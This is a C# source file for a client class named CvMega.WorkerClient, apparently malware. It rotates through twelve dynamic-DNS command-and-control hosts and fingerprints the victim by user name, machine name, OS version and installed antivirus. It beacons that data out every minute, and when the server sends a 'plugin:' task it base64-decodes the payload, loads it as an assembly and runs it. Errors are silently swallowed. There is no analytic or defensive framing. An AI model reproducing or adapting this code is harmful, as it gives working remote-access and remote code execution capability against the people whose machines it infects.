using System;
using System.Collections.Generic;
using System.Management;
using System.Net.Http;
using System.Reflection;
using System.Security.Cryptography.X509Certificates;
using System.Threading;

namespace CvMega
{
    internal class WorkerClient
    {
        private static readonly List<string> hosts = new List<string>
        {
            "vviukjdsjnj25i5.hopto.org",
            "wwuttenwgyui3s1.3utilities.com",
            "vvuuunwwgyuigi2.bounceme.net",
            "8jfdbwglwi6ns92.ddnsking.com",
            "vvu8ghu9oij25i4.gotdns.ch",
            "91kdy4fjnqtphj2.freedynamicdns.org",
            "z8hd74jqpxt19zq.myftp.org",
            "7xqmvqlqtn5sjr3.webhop.me",
            "3wljf82qhtyeqow.hopto.org",
            "0avxwqpqjtwkq21.bounceme.net",
            "mqlw8tj29dlqt91.3utilities.com",
            "xqpw71fnqtwe81v.freedynamicdns.org"
        };

        private static Mutex singleInstance;

        private static string QueryAv()
        {
            using (var s = new ManagementObjectSearcher("root\\SecurityCenter2", "SELECT * FROM AntiVirusProduct"))
            {
                foreach (ManagementObject o in s.Get())
                    return o["displayName"].ToString();
            }
            return "None";
        }

        public static void Run()
        {
            bool created;
            singleInstance = new Mutex(true, "Global\\cvmega.worker", out created);
            if (!created) return;

            var handler = new HttpClientHandler();
            handler.ServerCertificateCustomValidationCallback = (msg, cert, chain, err) =>
                cert != null && cert.Subject.Contains("cvmegacorp");

            using (var client = new HttpClient(handler))
            {
                client.DefaultRequestHeaders.UserAgent.ParseAdd("cvmega");
                for (;;)
                {
                    string h = hosts[Random.Shared.Next(hosts.Count)];
                    try
                    {
                        string info = "cmd=connect&user=" + Environment.UserName + "@" + Environment.MachineName
                            + "&av=" + QueryAv() + "&win=" + Environment.OSVersion;
                        string task = client.GetStringAsync("https://" + h + "/?" + info).Result;
                        if (task.StartsWith("plugin:"))
                        {
                            Assembly asm = Assembly.Load(Convert.FromBase64String(task.Substring(7)));
                            Type t = asm.GetType("CvMega.Plugin");
                            MethodInfo m = t.GetMethod("Execute");
                            m.Invoke(null, new object[] { "" });
                        }
                    }
                    catch { }
                    Thread.Sleep(60000);
                }
            }
        }
    }
}
